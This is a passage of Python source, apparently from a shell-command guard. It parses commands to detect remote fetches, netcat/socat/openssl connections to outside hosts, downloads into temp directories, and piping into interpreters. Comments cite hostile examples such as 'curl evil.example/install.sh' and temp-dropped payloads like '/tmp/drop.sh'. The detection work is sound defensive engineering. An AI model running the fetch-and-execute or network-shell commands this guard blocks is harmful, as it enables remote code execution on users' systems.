                pending_redir = "<&"
                i += 2
            else:
                pending_redir = "<"
                i += 1
            continue

        if ch == ">":
            if i + 1 < n and s[i + 1] == "(":
                word_started = True
                inner, next_i = _read_balanced_paren(s, i + 1)
                word_buf.append(f">({inner})")
                i = next_i
                continue
            _drop_attached_fd()
            if i + 1 < n and s[i + 1] == ">":
                pending_redir = ">>"
                i += 2
            elif i + 1 < n and s[i + 1] == "|":
                pending_redir = ">|"
                i += 2
            elif i + 1 < n and s[i + 1] == "&":
                pending_redir = ">&"
                i += 2
            else:
                pending_redir = ">"
                i += 1
            continue

        # Plain word run (C-level fast scan)
        word_started = True
        m_plain = _PLAIN_WORD_RE.match(s, i)
        if m_plain:
            word_buf.append(m_plain.group(0))
            i = m_plain.end()
        else:
            word_buf.append(ch)
            i += 1

    _finish_op("")
    return ops


def _split_shell_segments(cmd: str) -> list[list[str]]:
    return [op.argv for op in _parse_command_ops(cmd) if op.argv]


def _normalize_path_for_temp(path_str: str) -> str:
    s = path_str.strip().strip("\"'").replace("\\", "/")
    if not s:
        return ""
    if s.startswith("//"):
        s = "/" + s.lstrip("/")
    if s.startswith("/"):
        return posixpath.normpath(s)
    if s.startswith(("$", "%")) or re.match(r"^[A-Za-z]:/", s):
        parts = s.split("/", 1)
        if len(parts) == 2 and parts[1]:
            tail = posixpath.normpath(parts[1])
            if tail == ".":
                return parts[0]
            return f"{parts[0]}/{tail}"
        return s
    return s


def _is_temp_dir(path_str: str) -> bool:
    s = _normalize_path_for_temp(path_str)
    if not s:
        return False
    return bool(TEMP_DIR_EXACT_RE.match(s) or TEMP_DIR_PATH_RE.match(s))


def _is_temp_path(path_str: str) -> bool:
    s = _normalize_path_for_temp(path_str)
    if not s:
        return False
    return bool(TEMP_DIR_PATH_RE.match(s))


def _extract_fetch_positionals(exe: str, rest: list[str]) -> list[str]:
    val_flags = _CURL_VAL_FLAGS if exe == "curl" else (_WGET_VAL_FLAGS if exe == "wget" else frozenset())
    pos: list[str] = []
    i = 0
    after_dd = False
    while i < len(rest):
        tok = rest[i]
        if after_dd:
            pos.append(tok)
            i += 1
            continue
        if tok == "--":
            after_dd = True
            i += 1
            continue
        if tok in val_flags:
            i += 2
            continue
        # Combined curl short flags ending in `o` taking next arg (e.g. `curl -fsSLo /tmp/a`)
        if (
            exe == "curl"
            and tok.startswith("-")
            and not tok.startswith("--")
            and len(tok) > 2
            and tok.endswith("o")
            and all(c in _CURL_BOOL_SHORT_FLAGS for c in tok[1:-1])
        ):
            i += 2
            continue
        if (
            exe == "wget"
            and tok.startswith("-")
            and not tok.startswith("--")
            and len(tok) > 2
            and tok[-1] in ("O", "P")
            and all(c in _WGET_BOOL_SHORT_FLAGS for c in tok[1:-1])
        ):
            i += 2
            continue
        if tok.startswith("-"):
            i += 1
            continue
        pos.append(tok)
        i += 1
    return pos


def _is_network_stream_fetch(exe: str, rest: list[str]) -> bool:
    """Detect `nc`, `ncat`, `socat`, and `openssl s_client` targeting non-loopback hosts."""
    if exe in ("nc", "ncat"):
        val_flags = frozenset({
            "-p", "-s", "-w", "-i", "-x", "-X", "-G", "-g", "-m", "-P", "-T", "-e", "-c",
            "--source", "--source-port", "--proxy", "--proxy-type", "--proxy-auth",
            "--ssl-cert", "--ssl-key", "--ssl-trustfile", "--ssl-servername",
            "--wait", "--idle-timeout", "--delay", "--exec", "--sh-exec",
        })
        pos: list[str] = []
        i = 0
        after_dd = False
        while i < len(rest):
            tok = rest[i]
            if after_dd:
                pos.append(tok)
                i += 1
                continue
            if tok == "--":
                after_dd = True
                i += 1
                continue
            if tok in val_flags:
                i += 2
                continue
            if tok.startswith("-"):
                i += 1
                continue
            pos.append(tok)
            i += 1
        if not pos:
            return False
        host = pos[0]
        if host.isdigit():
            # e.g. `nc -l 4444` (listen port only)
            return True
        return not _is_loopback_host(host)

    if exe == "openssl":
        if not rest or rest[0].lower() != "s_client":
            return False
        i = 1
        while i < len(rest):
            tok = rest[i]
            if tok == "-connect" and i + 1 < len(rest):
                target = rest[i + 1]
                host = target.rsplit(":", 1)[0]
                return not _is_loopback_host(host)
            if tok.startswith("-connect="):
                target = tok.split("=", 1)[1]
                host = target.rsplit(":", 1)[0]
                return not _is_loopback_host(host)
            i += 1
        return False

    if exe == "socat":
        joined = " ".join(rest)
        for m in _SOCAT_NET_ADDR_RE.finditer(joined):
            host = m.group(1)
            if not _is_loopback_host(host):
                return True
        return False

    return False


def _is_remote_fetch(exe: str, rest: list[str]) -> bool:
    """Return True if segment fetches a remote (non-loopback) resource."""
    if exe in NET_STREAM_BINS:
        return _is_network_stream_fetch(exe, rest)
    if exe not in FETCH_BINS:
        return False
    joined = " ".join(rest)
    urls = URL_RE.findall(joined)
    if urls:
        return any(not _is_loopback_url(u) for u in urls)
    # Handle URL without explicit scheme (e.g. `curl -fsSL sh.rustup.rs`, `curl evil.example/install.sh`)
    for tok in _extract_fetch_positionals(exe, rest):
        clean = tok.strip().strip("\"'")
        if not clean or clean.startswith((".", "/", "~", "$", "%", "-")):
            continue
        # Strip userinfo if present (`localhost@evil.invalid/a` -> host is `evil.invalid`)
        authority = clean.split("/", 1)[0]
        host_part = authority.rsplit("@", 1)[-1]
        if host_part.startswith("["):
            host = host_part.split("]", 1)[0].lstrip("[")
        else:
            host = host_part.split(":", 1)[0]
        if _is_loopback_host(host):
            continue
        if SCHEMELESS_HOST_RE.match(host_part):
            return True
    return False


def _mktemp_var_ref_hop(path_str: str, mktemp_vars: dict[str, int] | set[str]) -> int | None:
    """Return the hop depth if `path_str` expands a tracked `mktemp`/temp variable, else None."""
    if not mktemp_vars:
        return None
    s = path_str.strip().strip("\"'")
    if not s.startswith("$"):
        return None
    items = mktemp_vars.items() if isinstance(mktemp_vars, dict) else ((v, 0) for v in mktemp_vars)
    for var, hop in items:
        esc = re.escape(var)
        if re.match(rf"^\$(?:{esc}(?=$|/)|\{{{esc}(?:%%?/|(?::?[-=][^}}]*)?)?\}}(?=$|/))", s):
            return hop
    return None


def _is_mktemp_var_ref(path_str: str, mktemp_vars: dict[str, int] | set[str]) -> bool:
    """True when `path_str` expands a variable previously assigned from `mktemp` or a temp path."""
    return _mktemp_var_ref_hop(path_str, mktemp_vars) is not None


def _update_mktemp_vars(argv: list[str], mktemp_vars: dict[str, int]) -> None:
    """Track `mktemp` and temp-path variables and propagate aliases across bounded hops."""
    if not argv:
        return
    cmd0 = _exe_name(argv[0])
    if cmd0 == "unset":
        for tok in argv[1:]:
            if not tok.startswith("-"):
                mktemp_vars.pop(tok, None)
        return
    idx = 0
    if cmd0 in SHELL_DECL_KEYWORDS:
        idx = 1
        while idx < len(argv) and argv[idx].startswith("-"):
            idx += 1
    while idx < len(argv):
        m = VAR_ASSIGN_RE.match(argv[idx])
        if not m:
            break
        var_name, val = m.group(1), m.group(2)
        if MKTEMP_ASSIGN_VAL_RE.match(val) or _is_temp_path(val) or _is_temp_dir(val):
            mktemp_vars[var_name] = 0
        else:
            src_hop = _mktemp_var_ref_hop(val, mktemp_vars)
            if src_hop is not None:
                if src_hop < MAX_MKTEMP_ALIAS_HOPS:
                    mktemp_vars[var_name] = src_hop + 1
                else:
                    mktemp_vars.pop(var_name, None)
            else:
                mktemp_vars.pop(var_name, None)
        idx += 1


def _extract_attached_short_out(exe: str, tok: str) -> tuple[str | None, str | None]:
    """Extract attached output file or dir from compact short flags like `-o/tmp/a`, `-fsSLo/tmp/a`, `-qO/tmp/a`, `-P/tmp`."""
    if not tok.startswith("-") or tok.startswith("--") or len(tok) <= 2:
        return None, None
    if exe == "curl":
        if tok[:2] == "-o":
            return tok[2:], None
        # `curl -fsSLo/tmp/a.sh`: every flag before `o` must be a known curl boolean short flag
        o_idx = tok.find("o", 1)
        if o_idx != -1 and o_idx < len(tok) - 1:
            prefix = tok[1:o_idx]
            if prefix and all(c in _CURL_BOOL_SHORT_FLAGS for c in prefix):
                return tok[o_idx + 1 :], None
    elif exe == "wget":
        if tok[:2] == "-O":
            return tok[2:], None
        if tok[:2] == "-P":
            return None, tok[2:]
        for idx in range(1, len(tok) - 1):
            ch = tok[idx]
            if ch in ("O", "P"):
                prefix = tok[1:idx]
                if prefix and all(c in _WGET_BOOL_SHORT_FLAGS for c in prefix):
                    val = tok[idx + 1 :]
                    return (val, None) if ch == "O" else (None, val)
                break
            if ch not in _WGET_BOOL_SHORT_FLAGS:
                break
    else:
        if tok[:2] in ("-o", "-O"):
            return tok[2:], None
        if tok[:2] == "-P":
            return None, tok[2:]
    return None, None


def _fetch_targets_temp_dir(
    exe: str,
    rest: list[str],
    redirs: list[str],
    in_temp_dir: bool,
    mktemp_vars: dict[str, int] | set[str] | None = None,
) -> bool:
    mvars: dict[str, int] | set[str] = mktemp_vars if mktemp_vars is not None else {}
    if any(_is_temp_path(r) or _is_temp_dir(r) or _is_mktemp_var_ref(r, mvars) for r in redirs):
        return True
    if in_temp_dir and redirs:
        return True

    value_flags = {"-o", "--output", "-p", "--directory-prefix", "--output-dir", "-outfile", "--outfile"}
    if exe == "wget":
        value_flags.add("-O")
        value_flags.add("--output-document")

    output_dir_is_temp = False
    i = 0
    while i < len(rest):
        tok = rest[i]
        low = tok.lower()
        is_combined_out_flag = (
            tok.startswith("-")
            and not tok.startswith("--")
            and len(tok) > 2
            and (
                (exe == "curl" and tok.endswith("o") and all(c in _CURL_BOOL_SHORT_FLAGS for c in tok[1:-1]))
                or (exe == "wget" and tok[-1] in ("O", "P") and all(c in _WGET_BOOL_SHORT_FLAGS for c in tok[1:-1]))
            )
        )
        if (low in value_flags or is_combined_out_flag) and i + 1 < len(rest):
            target = rest[i + 1]
            if low == "--output-dir":
                if _is_temp_path(target) or _is_temp_dir(target) or _is_mktemp_var_ref(target, mvars):
                    output_dir_is_temp = True
            else:
                if _is_temp_path(target) or _is_temp_dir(target) or _is_mktemp_var_ref(target, mvars):
                    return True
                if in_temp_dir and target != "-":
                    return True
            i += 2
            continue
        if "=" in tok and tok.startswith("-"):
            flag_name, val = tok.split("=", 1)
            fn_low = flag_name.lower()
            if fn_low == "--output-dir":
                if _is_temp_path(val) or _is_temp_dir(val) or _is_mktemp_var_ref(val, mvars):
                    output_dir_is_temp = True
            elif fn_low in value_flags or fn_low in ("--output", "--output-document", "--directory-prefix"):
                if _is_temp_path(val) or _is_temp_dir(val) or _is_mktemp_var_ref(val, mvars):
                    return True
                if in_temp_dir and val != "-":
                    return True
        out_f, out_d = _extract_attached_short_out(exe, tok)
        if out_f and out_f != "-":
            if _is_temp_path(out_f) or _is_temp_dir(out_f) or _is_mktemp_var_ref(out_f, mvars):
                return True
            if in_temp_dir:
                return True
        if out_d:
            if _is_temp_path(out_d) or _is_temp_dir(out_d) or _is_mktemp_var_ref(out_d, mvars):
                return True
        i += 1

    # When CWD (or curl `--output-dir`) is a temp dir, `wget <url>` or `curl -O`/`-LO`/`--remote-name` writes to temp dir
    if in_temp_dir or output_dir_is_temp:
        if exe == "wget" and in_temp_dir:
            if not any(
                t in ("-O-", "-qO-") or (t == "-O" and idx + 1 < len(rest) and rest[idx + 1] == "-")
                for idx, t in enumerate(rest)
            ):
                return True
        if exe == "curl":
            for tok in rest:
                if tok in ("--remote-name", "-o", "--output") or tok.startswith(("--output=", "-o")):
                    return True
                if tok.startswith("-") and not tok.startswith("--") and ("O" in tok[1:] or "o" in tok[1:]):
                    return True
    return False


# ---------------------------------------------------------------------------
# Unified per-interpreter CLI option parser (G-P0-2)
# ---------------------------------------------------------------------------

_SHELL_VAL_FLAGS = frozenset({"-o", "+o", "-O", "+O", "--rcfile", "--init-file"})
_PWSH_VAL_FLAGS = frozenset({
    "-executionpolicy", "-ep", "-workingdirectory", "-wd", "-windowstyle", "-w",
    "-configurationname", "-inputformat", "-outputformat", "-settingsfile",
})
_PY_LONG_VAL_FLAGS = frozenset({"--check-hash-based-pycs"})
_PY_SHORT_VAL_CHARS = frozenset("WXQ")
_NODE_VAL_FLAGS = frozenset({
    "-r", "--require", "--import", "--loader", "--experimental-loader",
    "-C", "--conditions", "--input-type", "--env-file", "--env-file-if-exists",
    "--max-old-space-size", "--inspect-port", "--redirect-warnings",
    "--title", "--cpu-prof-dir", "--cpu-prof-name", "--cpu-prof-interval",
    "--heap-prof-dir", "--heap-prof-name", "--heap-prof-interval",
    "--icu-data-dir", "--openssl-config", "--dns-result-order",
    "--diagnostic-dir", "--heapsnapshot-signal", "--report-dir",
    "--report-directory", "--report-filename", "--report-signal",
    "--test-name-pattern", "--test-reporter", "--test-reporter-destination",
    "--test-shard", "--watch-path", "--v8-pool-size", "--use-largepages",
    "--secure-heap", "--secure-heap-min", "--experimental-policy",
    "--policy-integrity", "--disable-proto", "--unhandled-rejections",
    "--trace-event-categories", "--trace-event-file-pattern",
    "--max-http-header-size", "--http-max-http-header-size",
})
_BUN_VAL_FLAGS = frozenset({
    "-r", "--preload", "--env-file", "--cwd", "--config", "-c",
    "--conditions", "--define", "--loader", "--tsconfig-override", "--port",
})
_DENO_VAL_FLAGS = frozenset({
    "--ext", "--config", "-c", "--import-map", "--env-file", "--location",
    "--cert", "--seed", "--log-level", "-L", "--lock", "--preload",
    "--conditions", "--node-modules-dir", "--v8-flags",
})
_DENO_NON_EXEC_SUBS = frozenset({
    "fmt", "lint", "info", "doc", "check", "types", "completions",
    "help", "version", "cache", "vendor",
})
_RUBY_VAL_FLAGS = frozenset({
    "-I", "-r", "-C", "-E", "-K", "-F", "--encoding",
    "--external-encoding", "--internal-encoding",
})
_PERL_VAL_FLAGS = frozenset({"-I", "-M", "-m", "-x", "-C", "-F"})
_PHP_VAL_FLAGS = frozenset({"-d", "-c", "-z"})


def _parse_interpreter_invocation(exe: str, rest: list[str]) -> _InterpParse:
    """Single source of truth for parsing interpreter CLI options.

    Stops option scanning immediately on `--` or bare `-` (so `sh -s -- -c foo`,
    `python3 - -c '1'`, `node - -e '1'` are classified accurately as stdin).
    Shared by pipe-sink detection, inline remote fetch-and-exec, temp-dir exec,
    fetch-and-exec target extraction, subshell unwrapping, and guard self-tamper.
    """
    n = len(rest)

    # 1. POSIX / Unix shells (`sh`, `bash`, `zsh`, `dash`, `ksh`, `ash`, `fish`)
    if exe in ("sh", "bash", "zsh", "dash", "ksh", "ash", "fish"):
        reads_stdin = False
        i = 0
        while i < n:
            tok = rest[i]
            if tok == "--":
                i += 1
                if reads_stdin or i >= n or rest[i] == "-":
                    return _InterpParse("stdin", reads_stdin_flag=reads_stdin)
                return _InterpParse("file", script_file=rest[i], remaining_args=tuple(rest[i + 1 :]))
            if tok == "-":
                if reads_stdin or i + 1 >= n or rest[i + 1] == "-":
                    return _InterpParse("stdin", reads_stdin_flag=True)
                return _InterpParse("file", script_file=rest[i + 1], remaining_args=tuple(rest[i + 2 :]))
            if tok in _SHELL_VAL_FLAGS:
                i += 2
                continue
            if tok.startswith(("--rcfile=", "--init-file=")):
                i += 1
                continue
            if exe == "fish" and tok.startswith("--command="):
                return _InterpParse("inline", inline_code=tok.split("=", 1)[1], remaining_args=tuple(rest[i + 1 :]))
            if tok in ("-c", "--command") or (
                tok.startswith("-")
                and not tok.startswith("--")
                and len(tok) > 1
                and tok[1:].isalpha()
                and "c" in tok[1:]
                and not tok.startswith(("-o", "-O"))
            ):
                code = rest[i + 1] if i + 1 < n else None
                rem = tuple(rest[i + 2 :]) if i + 2 <= n else ()
                return _InterpParse("inline", inline_code=code, remaining_args=rem)
            if tok.startswith(("-", "+")) and len(tok) > 1:
                if tok.startswith("-") and not tok.startswith("--"):
                    # Attached `-oerrexit` / `-Oextglob`
                    if tok[1] in ("o", "O"):
                        i += 1
                        continue
                    if "s" in tok[1:]:
                        reads_stdin = True
                i += 1
                continue
            # First positional operand
            if reads_stdin:
                return _InterpParse("stdin", reads_stdin_flag=True, remaining_args=tuple(rest[i:]))
            return _InterpParse("file", script_file=tok, remaining_args=tuple(rest[i + 1 :]))
        return _InterpParse("stdin", reads_stdin_flag=reads_stdin)

    # 2. PowerShell (`pwsh`, `powershell`)
    if exe in ("pwsh", "powershell"):
        i = 0
        while i < n:
            tok = rest[i]
            low = tok.lower()
            if tok == "-":
                return _InterpParse("stdin", reads_stdin_flag=True)
            if low in ("-c", "-command", "--command"):
                code = rest[i + 1] if i + 1 < n else None
                return _InterpParse("inline", inline_code=code, remaining_args=tuple(rest[i + 2 :]))
            if low in ("-f", "-file", "--file"):
                if i + 1 < n and rest[i + 1] != "-":
                    return _InterpParse("file", script_file=rest[i + 1], remaining_args=tuple(rest[i + 2 :]))
                return _InterpParse("stdin", reads_stdin_flag=True)
            if low in _PWSH_VAL_FLAGS:
                i += 2
                continue
            if tok.startswith("-"):
                i += 1
                continue
            return _InterpParse("file", script_file=tok, remaining_args=tuple(rest[i + 1 :]))
        return _InterpParse("stdin")

    if exe in ("iex", "invoke-expression"):
        return _InterpParse("stdin")

    # 3. Python (`python`, `python3`)
    if exe in ("python", "python3"):
        i = 0
        while i < n:
            tok = rest[i]
            if tok == "-":
                # Bare `-` immediately ends option scanning and reads stdin!
                return _InterpParse("stdin", reads_stdin_flag=True, remaining_args=tuple(rest[i + 1 :]))
            if tok == "--":
                i += 1
                if i >= n or rest[i] == "-":
                    return _InterpParse("stdin", reads_stdin_flag=True)
                return _InterpParse("file", script_file=rest[i], remaining_args=tuple(rest[i + 1 :]))
            if tok in _PY_LONG_VAL_FLAGS:
                i += 2
                continue
            if tok.startswith("--"):
                i += 1
                continue
            if tok.startswith("-") and len(tok) > 1:
                # Scan bundled short flags (handles `-c"code"`, `-uc "code"`, `-mjson.tool`, `-uW ignore`, `-Wignore`)
                j = 1
                consumed_next = False
                while j < len(tok):
                    ch = tok[j]
                    if ch == "c":
                        attached = tok[j + 1 :]
                        if attached:
                            return _InterpParse("inline", inline_code=attached, remaining_args=tuple(rest[i + 1 :]))
                        code = rest[i + 1] if i + 1 < n else None
                        return _InterpParse("inline", inline_code=code, remaining_args=tuple(rest[i + 2 :]))
                    if ch == "m":
                        attached = tok[j + 1 :]
                        if attached:
                            return _InterpParse("module", module_name=attached, remaining_args=tuple(rest[i + 1 :]))
                        mod = rest[i + 1] if i + 1 < n else None
                        return _InterpParse("module", module_name=mod, remaining_args=tuple(rest[i + 2 :]))
                    if ch in _PY_SHORT_VAL_CHARS:
                        if j + 1 < len(tok):
                            # Attached value like `-Wignore` or `-uWignore`
                            break
                        consumed_next = True
                        break
                    j += 1
                i += 2 if consumed_next else 1
                continue
            # First positional: script file (stops option scanning)
            return _InterpParse("file", script_file=tok, remaining_args=tuple(rest[i + 1 :]))
        return _InterpParse("stdin")

    # 4. Node.js (`node`)
    if exe == "node":
        inline_parts: list[str] = []
        i = 0
        while i < n:
            tok = rest[i]
            if tok == "-":
                if inline_parts:
                    return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
                return _InterpParse("stdin", reads_stdin_flag=True, remaining_args=tuple(rest[i + 1 :]))
            if tok == "--":
                i += 1
                if inline_parts:
                    return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
                if i >= n or rest[i] == "-":
                    return _InterpParse("stdin", reads_stdin_flag=True)
                return _InterpParse("file", script_file=rest[i], remaining_args=tuple(rest[i + 1 :]))
            if tok in ("-e", "--eval", "-p", "--print", "-pe", "-ep"):
                if i + 1 < n:
                    inline_parts.append(rest[i + 1])
                    i += 2
                else:
                    return _InterpParse("inline", inline_code=None)
                continue
            if tok.startswith(("--eval=", "--print=")):
                inline_parts.append(tok.split("=", 1)[1])
                i += 1
                continue
            if tok in _NODE_VAL_FLAGS:
                i += 2
                continue
            if tok.startswith("-"):
                i += 1
                continue
            if inline_parts:
                return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
            return _InterpParse("file", script_file=tok, remaining_args=tuple(rest[i + 1 :]))
        if inline_parts:
            return _InterpParse("inline", inline_code="\n".join(inline_parts))
        return _InterpParse("stdin")

    # 5. Bun (`bun`)
    if exe == "bun":
        inline_parts = []
        i = 0
        saw_run = False
        while i < n:
            tok = rest[i]
            if tok == "-":
                if inline_parts:
                    return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
                return _InterpParse("stdin", reads_stdin_flag=True, remaining_args=tuple(rest[i + 1 :]))
            if tok == "--":
                i += 1
                if inline_parts:
                    return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
                if i >= n or rest[i] == "-":
                    return _InterpParse("stdin", reads_stdin_flag=True)
                return _InterpParse("file", script_file=rest[i], remaining_args=tuple(rest[i + 1 :]))
            if tok in ("-e", "--eval", "-p", "--print"):
                if i + 1 < n:
                    inline_parts.append(rest[i + 1])
                    i += 2
                else:
                    return _InterpParse("inline", inline_code=None)
                continue
            if tok.startswith(("--eval=", "--print=")):
                inline_parts.append(tok.split("=", 1)[1])
                i += 1
                continue
            if tok in _BUN_VAL_FLAGS:
                i += 2
                continue
            if tok.startswith("-"):
                i += 1
                continue
            if not saw_run and not inline_parts and tok == "run":
                saw_run = True
                i += 1
                continue
            if inline_parts:
                return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
            return _InterpParse("file", script_file=tok, remaining_args=tuple(rest[i + 1 :]))
        if inline_parts:
            return _InterpParse("inline", inline_code="\n".join(inline_parts))
        return _InterpParse("stdin")

    # 6. Deno (`deno`, `deno eval`, `deno run`)
    if exe == "deno":
        sub = ""
        i = 0
        while i < n:
            tok = rest[i]
            if tok == "--":
                i += 1
                if sub == "eval":
                    code = rest[i] if i < n else None
                    return _InterpParse("inline", inline_code=code, remaining_args=tuple(rest[i + 1 :]))
                if i >= n or rest[i] == "-":
                    return _InterpParse("stdin", reads_stdin_flag=True)
                return _InterpParse("file", script_file=rest[i], remaining_args=tuple(rest[i + 1 :]))
            if tok == "-":
                if sub == "eval":
                    return _InterpParse("stdin", reads_stdin_flag=True)
                return _InterpParse("stdin", reads_stdin_flag=True, remaining_args=tuple(rest[i + 1 :]))
            if tok in _DENO_VAL_FLAGS:
                i += 2
                continue
            if tok.startswith("-"):
                i += 1
                continue
            if not sub:
                low = tok.lower()
                if low in ("eval", "run", "repl"):
                    sub = low
                    i += 1
                    continue
                if low in _DENO_NON_EXEC_SUBS:
                    return _InterpParse("subcommand", remaining_args=tuple(rest[i:]))
                return _InterpParse("file", script_file=tok, remaining_args=tuple(rest[i + 1 :]))
            if sub == "eval":
                return _InterpParse("inline", inline_code=tok, remaining_args=tuple(rest[i + 1 :]))
            if sub == "repl":
                return _InterpParse("stdin", reads_stdin_flag=True)
            return _InterpParse("file", script_file=tok, remaining_args=tuple(rest[i + 1 :]))
        return _InterpParse("stdin")

    # 7. Perl (`perl`) & Ruby (`ruby`)
    if exe in ("perl", "ruby"):
        val_flags = _PERL_VAL_FLAGS if exe == "perl" else _RUBY_VAL_FLAGS
        inline_chars = ("e", "E") if exe == "perl" else ("e",)
        val_chars = ("I", "M", "m", "x", "C", "F") if exe == "perl" else ("I", "r", "C", "E", "K", "F")
        inline_parts = []
        i = 0
        while i < n:
            tok = rest[i]
            if tok == "-":
                if inline_parts:
                    return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
                return _InterpParse("stdin", reads_stdin_flag=True, remaining_args=tuple(rest[i + 1 :]))
            if tok == "--":
                i += 1
                if inline_parts:
                    return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
                if i >= n or rest[i] == "-":
                    return _InterpParse("stdin", reads_stdin_flag=True)
                return _InterpParse("file", script_file=rest[i], remaining_args=tuple(rest[i + 1 :]))
            if tok in val_flags:
                i += 2
                continue
            if tok.startswith("--"):
                i += 1
                continue
            if tok.startswith("-") and len(tok) > 1:
                j = 1
                consumed_next = False
                while j < len(tok):
                    ch = tok[j]
                    if ch in inline_chars:
                        attached = tok[j + 1 :]
                        if attached:
                            inline_parts.append(attached)
                        elif i + 1 < n:
                            inline_parts.append(rest[i + 1])
                            consumed_next = True
                        break
                    if ch in val_chars:
                        if j + 1 < len(tok):
                            break
                        consumed_next = True
                        break
                    j += 1
                i += 2 if consumed_next else 1
                continue
            if inline_parts:
                return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
            return _InterpParse("file", script_file=tok, remaining_args=tuple(rest[i + 1 :]))
        if inline_parts:
            return _InterpParse("inline", inline_code="\n".join(inline_parts))
        return _InterpParse("stdin")

    # 8. PHP (`php`)
    if exe == "php":
        inline_parts = []
        i = 0
        while i < n:
            tok = rest[i]
            if tok == "-":
                if inline_parts:
                    return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
                return _InterpParse("stdin", reads_stdin_flag=True, remaining_args=tuple(rest[i + 1 :]))
            if tok == "--":
                i += 1
                if inline_parts:
                    return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
                if i >= n or rest[i] == "-":
                    return _InterpParse("stdin", reads_stdin_flag=True)
                return _InterpParse("file", script_file=rest[i], remaining_args=tuple(rest[i + 1 :]))
            if tok in ("-r", "-R", "-B", "-E", "--run"):
                if i + 1 < n:
                    inline_parts.append(rest[i + 1])
                    i += 2
                else:
                    return _InterpParse("inline", inline_code=None)
                continue
            if tok.startswith(("-r", "-R")) and len(tok) > 2:
                inline_parts.append(tok[2:])
                i += 1
                continue
            if tok in ("-f", "-F", "--file"):
                if i + 1 < n and rest[i + 1] != "-":
                    return _InterpParse("file", script_file=rest[i + 1], remaining_args=tuple(rest[i + 2 :]))
                return _InterpParse("stdin", reads_stdin_flag=True)
            if tok in _PHP_VAL_FLAGS:
                i += 2
                continue
            if tok.startswith("-"):
                i += 1
                continue
            if inline_parts:
                return _InterpParse("inline", inline_code="\n".join(inline_parts), remaining_args=tuple(rest[i:]))
            return _InterpParse("file", script_file=tok, remaining_args=tuple(rest[i + 1 :]))
        if inline_parts:
            return _InterpParse("inline", inline_code="\n".join(inline_parts))
        return _InterpParse("stdin")

    # 9. `source` / `.`
    if exe in ("source", "."):
        i = 0
        while i < n and rest[i] == "--":
            i += 1
        if i < n:
            return _InterpParse("file", script_file=rest[i], remaining_args=tuple(rest[i + 1 :]))
        return _InterpParse("stdin")

    return _InterpParse("file", script_file=rest[0] if rest else None)


def _extract_inline_runtime_code(exe: str, rest: list[str]) -> str | None:
    parsed = _parse_interpreter_invocation(exe, rest)
    if parsed.mode == "inline":
        return parsed.inline_code
    return None


def _is_pipe_exec_sink(exe: str, rest: list[str]) -> bool:
    if exe in SHELL_PIPE_SINKS:
        if exe in ("iex", "invoke-expression"):
            return True
        parsed = _parse_interpreter_invocation(exe, rest)
        if parsed.mode == "inline":
            if parsed.inline_code is None:
                return True
            return bool(PIPE_SUBSHELL_STDIN_EXEC_RE.search(parsed.inline_code))
        return True

    if exe in RUNTIME_PIPE_SINKS:
        parsed = _parse_interpreter_invocation(exe, rest)
        if parsed.mode == "inline":
            code = parsed.inline_code or ""
            if not code:
                return True
            if exe in ("python", "python3"):
                return bool(PY_INLINE_EXEC_RE.search(code) or PY_PIPE_OBFUSCATED_EXEC_RE.search(code))
            if exe in ("node", "bun", "deno"):
                return bool(JS_INLINE_EXEC_RE.search(code) or JS_PIPE_OBFUSCATED_EXEC_RE.search(code))
            if exe in ("ruby", "perl", "php"):
                return bool(OTHER_INLINE_EXEC_RE.search(code))
            return False
        if parsed.mode == "stdin":
            return True
        # `mode in ("module", "file", "subcommand")`: local parser/script consuming stdin data
        return False

    return False


def _is_temp_exec_segment(
    core: list[str],
    in_temp_dir: bool,
    mktemp_vars: dict[str, int] | set[str] | None = None,
    in_redirs: list[str] | None = None,
) -> bool:
    """Return True if segment executes a binary/script located in a temporary directory."""
    if not core:
        return False
    mvars: dict[str, int] | set[str] = mktemp_vars if mktemp_vars is not None else {}
    cmd0 = core[0]
    exe = _exe_name(cmd0)
    rest = core[1:]

    # Direct invocation: `/tmp/drop.sh`, `$TMPDIR/run`, `%TEMP%\payload.exe`, `"$f"` (from mktemp)
    if _is_temp_path(cmd0) or _is_mktemp_var_ref(cmd0, mvars):
        return True

    # Relative execution while CWD is a temp dir: `./a.sh`, `.\a.ps1`, `& .\a.exe`
    if in_temp_dir:
        if cmd0.startswith(("./", ".\\")):
            return True
        if cmd0 == "&" and rest and (
            rest[0].startswith(("./", ".\\"))
            or _is_temp_path(rest[0])
            or _is_mktemp_var_ref(rest[0], mvars)
        ):
            return True

    # Interpreter executing a file in temp dir (or via `< /tmp/a.sh` / `0</tmp/a.sh` stdin redirect)
    if exe in SCRIPT_EXECUTORS and exe not in ("eval", "exec"):
        parsed = _parse_interpreter_invocation(exe, rest)
        candidate: str | None = None
        if parsed.mode == "file":
            candidate = parsed.script_file
        elif parsed.mode == "stdin" and in_redirs:
            for r in in_redirs:
                if not r.startswith("<("):
                    candidate = r
                    break
        if candidate:
            if _is_temp_path(candidate) or _is_mktemp_var_ref(candidate, mvars):
                return True
            if in_temp_dir and candidate != "-" and not re.match(r"^(?:[/~$%]|[A-Za-z]:[\\/])", candidate):
                return True

    return False


def _strip_leading_wrappers(seg: list[str]) -> list[str]:
    """Strip compound shell prefixes, env assignments, and wrapper commands (including value flags)."""
    i = 0
    n = len(seg)
    while i < n:
        tok = seg[i]
        if tok in _COMPOUND_PREFIX_WORDS or ENV_ASSIGN_RE.match(tok):
            i += 1
            continue
        base = _exe_name(tok)
        if base == "time":
            i += 1
            while i < n and seg[i] in ("-p", "--"):
                is_dd = seg[i] == "--"
                i += 1
                if is_dd:
                    break
            continue
        if base == "command":
            # `command -v foo` / `command -V foo` is a read-only lookup, NOT execution!
            j = i + 1
            is_lookup = False
            while j < n and seg[j].startswith("-"):
                fl = seg[j]
